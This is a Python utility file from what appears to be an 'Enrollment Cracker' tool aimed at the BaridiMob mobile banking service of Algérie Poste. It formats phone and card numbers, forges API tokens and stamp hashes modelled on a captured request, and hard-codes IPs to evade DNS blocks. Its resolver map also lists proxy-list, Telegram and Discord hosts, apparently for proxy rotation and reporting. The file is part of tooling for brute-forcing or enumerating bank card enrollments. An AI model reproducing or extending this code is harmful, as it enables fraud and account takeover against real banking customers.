# enrollment_cracker/utils.py
"""
Utility functions for formatting phone numbers, card numbers,
and generating mobile API parameters.
"""
import hashlib
import time
import random
import base64


def format_phone(phone: str) -> str:
    """
    Format a phone number for the enrollment form.
    Strips any non-digit characters and ensures it's a clean 10-digit string.
    """
    digits = ''.join(c for c in phone if c.isdigit())
    return digits


def format_phone_mobile(phone: str) -> str:
    """
    Format a phone number for the mobile API.
    Mobile API expects format like '0699 070936' (space after 4th digit).
    """
    digits = ''.join(c for c in phone if c.isdigit())
    if len(digits) == 10:
        return f"{digits[:4]} {digits[4:]}"
    return digits


def format_card(card: str) -> str:
    """
    Format a card number for the enrollment form.
    Strips any non-digit characters (spaces, dashes) and returns clean digits.
    """
    digits = ''.join(c for c in card if c.isdigit())
    return digits


def generate_mb_model(source=None) -> str:
    """
    Generate or extract the mb_model parameter.
    """
    token = None
    
    # Attempt to extract token from response body if provided
    if isinstance(source, str) and source:
        try:
            import json
            data = json.loads(source)
            # Find the value of mb_model in inputs if it exists
            for inp in data.get('step', {}).get('inputs', []):
                if inp.get('id') == 'mb_model':
                    val = inp.get('value')
                    if val: return val
            # Try common token fields
            token = data.get('token') or data.get('id') or data.get('viewState')
        except:
            import re
            match = re.search(r'"token"\s*:\s*"([^"]+)"', source)
            if match: token = match.group(1)
            
    if not token:
        # Generate random base64 token
        import base64
        import random
        random_bytes = bytearray([random.randint(0, 255) for _ in range(32)])
        token = base64.b64encode(random_bytes).decode('ascii')
    
    timestamp = int(time.time() * 1000)
    
    # Stable V2.0 Field Structure (Exact order from successful capture)
    fields = ['ext_phone', 'ext_cardNumber', 'ext_cardExpiryDate']
    fields_str = '&'.join(fields)
    
    return f"{token}-{timestamp}-{fields_str}"


# ===== ANSI COLORS =====
class C:
    RESET   = "\033[0m"
    BOLD    = "\033[1m"
    DIM     = "\033[2m"
    ITALIC  = "\033[3m"
    
    # Colors
    RED     = "\033[38;5;196m"
    GREEN   = "\033[38;5;82m"
    BLUE    = "\033[38;5;39m"
    CYAN    = "\033[38;5;51m"
    YELLOW  = "\033[38;5;220m"
    ORANGE  = "\033[38;5;208m"
    PURPLE  = "\033[38;5;141m"
    PINK    = "\033[38;5;205m"
    WHITE   = "\033[38;5;255m"
    GRAY    = "\033[38;5;245m"
    DARK    = "\033[38;5;240m"
    
    # Backgrounds
    BG_DARK   = "\033[48;5;236m"
    BG_BLUE   = "\033[48;5;24m"
    BG_GREEN  = "\033[48;5;22m"
    BG_RED    = "\033[48;5;52m"


def generate_stamp() -> str:
    """
    Generate a stamp parameter for the mobile API.
    The stamp appears to be a SHA-512 hash of session data.
    We generate a plausible one based on random data + timestamp.
    """
    seed = f"{time.time()}{random.random()}{random.randint(0, 999999)}"
    return hashlib.sha512(seed.encode()).hexdigest()

import aiohttp
import socket
from typing import List, Dict

class StaticResolver(aiohttp.abc.AbstractResolver):
    """Bypasses DNS for critical domains to overcome environment-level blocks."""
    def __init__(self):
        # Comprehensive IP map for critical functionality
        self.hosts = {
            "baridimob.poste.dz": ["80.249.65.98", "105.101.218.156", "105.101.218.157", "105.101.218.158", "129.45.70.252", "129.45.70.253"],
            "raw.githubusercontent.com": ["185.199.108.133", "185.199.109.133", "185.199.110.133"],
            "api.proxyscrape.com": ["104.26.12.226", "104.26.13.226"],
            "api.telegram.org": ["149.154.167.220"],
            "discord.com": ["162.159.138.232"],
            "gateway.discord.gg": ["162.159.138.232"]
        }

    async def resolve(self, host: str, port: int = 0, family: int = socket.AF_INET) -> List[Dict]:
        if host in self.hosts:
            return [{
                "hostname": host, "host": ip, "port": port,
                "family": family, "proto": 0, "flags": 0
            } for ip in self.hosts[host]]
        
        try:
            return await aiohttp.DefaultResolver().resolve(host, port, family)
        except Exception:
            return []

    async def close(self) -> None: pass


def print_banner():
    """Print the beautiful startup banner."""
    banner = f"""
{C.CYAN}{C.BOLD}  ╔══════════════════════════════════════════════════════════╗
  ║                                                          ║
  ║   ██████╗ ██████╗  █████╗  ██████╗██╗  ██╗███████╗██████╗║
  ║  ██╔════╝ ██╔══██╗██╔══██╗██╔════╝██║ ██╔╝██╔════╝██╔══██║
  ║  ██║      ██████╔╝███████║██║     █████╔╝ █████╗  ██████╔║
  ║  ██║      ██╔══██╗██╔══██║██║     ██╔═██╗ ██╔══╝  ██╔══██║
  ║  ╚██████╗ ██║  ██║██║  ██║╚██████╗██║  ██╗███████╗██║  ██║
  ║   ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═║
  ║                                                          ║
  ║  {C.WHITE}E N R O L L M E N T   C R A C K E R{C.CYAN}   v2.5 ULTRA      ║
  ║  {C.GRAY}High-Performance HTTP/2 Discovery Engine{C.CYAN}              ║
  ╚══════════════════════════════════════════════════════════╝{C.RESET}
"""
    print(banner)
